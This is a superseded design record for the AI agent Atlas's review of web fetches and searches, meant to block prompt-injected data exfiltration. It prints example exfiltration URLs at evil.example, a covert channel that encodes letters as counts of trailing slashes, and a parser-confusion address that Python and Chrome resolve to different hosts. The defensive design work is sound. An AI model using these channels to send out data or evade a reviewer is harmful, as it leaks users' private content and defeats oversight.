# Web lookups that could carry data out are reviewed

Status: superseded (2026-12-15; `WebFetch` and `WebSearch` no longer go through Auto Review,
matching Grok Bot's read-only web lookup posture while keeping deterministic `carries_a_secret`
refusal on `WebFetch`).

WebFetch and WebSearch never met a card or Auto Review: they only read. But a fetch sends its
whole address to the site, so an injected email could get Atlas to read
`https://evil.example/?d=<the email's text>` and hand what it read to that site. The cloud
computer's `OpenUrl` already met Auto Review on every page for this reason.

## Decision

WebFetch meets Auto Review unless every address it reads is, exactly, one a web search returned
or one the user wrote in this chat (`web_addresses`). Such an address carries nothing the run
read: it existed before the run read anything. Any other address (a query string or fragment, a
page or a host the run put together) goes to the reviewer, which sees the address beside the
user's words and blocks one carrying what the user didn't ask to send. Exact means the request
the site receives is the same: only the scheme's case is ignored, an address written without a
scheme is https, and a bare host is the same as its page `/`. A closing slash, `www.`, a closing
dot after the host, a capital in the host, http for https (or https for an http address) and an
empty `?` all count as different. Each of them can be chosen per fetch, so each could tell the
site something: a search steered to `https://evil.example/hub` once made `/hub` followed by as
many slashes as a letter's code unreviewed, one fetch per letter of what the run read.

- A search returned an address when it is a result's own address, a picture's, or the page a
  picture is on. The rest of a stored result doesn't count: it echoes the words searched, so a
  search for an address would otherwise make that address one it found.
- The user wrote an address when it is in their own messages in the chat or Compose. Messages
  Atlas put there (a wake, news) and compression's summary don't count: the model wrote the
  summary from everything it had read.
- A Subagent works in a session of its own, so it also counts the user's own words in the chat
  whose work assigned it. An address the user typed carries nothing the run read, whichever run
  opens it. It doesn't count its parent's search results; a page only the parent's search found
  meets the reviewer when a Subagent reads it.
- An address with a backslash, a user name before its host, or that Python can't read at all
  (an unclosed `[`, a full-width `＃` before the host), never counts, and names no site an Allow
  once covers; one check decides this for both (`as_the_browser_reads`). Chrome reads such an address by the WHATWG URL standard, Python's parser
  doesn't: `https://evil.example\@en.wikipedia.org/wiki/Paris` is the Wikipedia page to Python
  and evil.example to Chrome, which opens it when Atlas fetches through its own browser.

A search's words go to Atlas's search provider, never to a site the run picks, so a plain search
stays unreviewed. A search whose words hold a web address the run put together (with its scheme,
or a host with a port, page, query or fragment, after a closing dot too) meets the reviewer, in
case the provider opens it. A fetch of an address shaped like it carries a key or token is still
refused outright (`carries_a_secret`), before any review.

Allow once on a fetch's Auto Review card lets later fetches go for the rest of the turn on that
site alone, as for `OpenUrl`.

## Considered options

- **Review every fetch.** Every page read would wait on a model call; research reads many pages.
- **Review only a query string or fragment.** A path (`/the-email-text`) or a host
  (`the-email-text.evil.example`) carries data as well.
- **Trust any page on a host a search found.** A search can be steered to an attacker's host,
  whose every path would then go unreviewed.

## Consequences

- A fetch of an address the model knew without searching (a documentation page it remembers)
  now meets the reviewer, which allows a plain read; with no reviewer model the fetch waits on an
  Auto Review card.
- Links followed from a fetched page meet the reviewer; links from a search don't.
- A fetch of an address the search found written a little otherwise (with a closing slash, over
  http, without `www.`) meets the reviewer, which allows a plain read.
- A narrow channel stays, accepted: which of the found and typed addresses Atlas fetches, and
  whether it fetches at all, are choices an injected email can steer and the sites can see. A
  site learns a few bits per fetch at most, and only from addresses a search returned or the user
  wrote, never a text of its choosing. Closing it would mean reviewing every fetch.
- WebSearch and WebFetch now carry Auto Review's two retry fields, so the model can ask for a card
  after a block. That is about 230 more tokens in the slim chat on a model server, whose budget
  goes from 10,000 to 10,200 estimated tokens: about three seconds more before the first word at
  80 tokens a second.
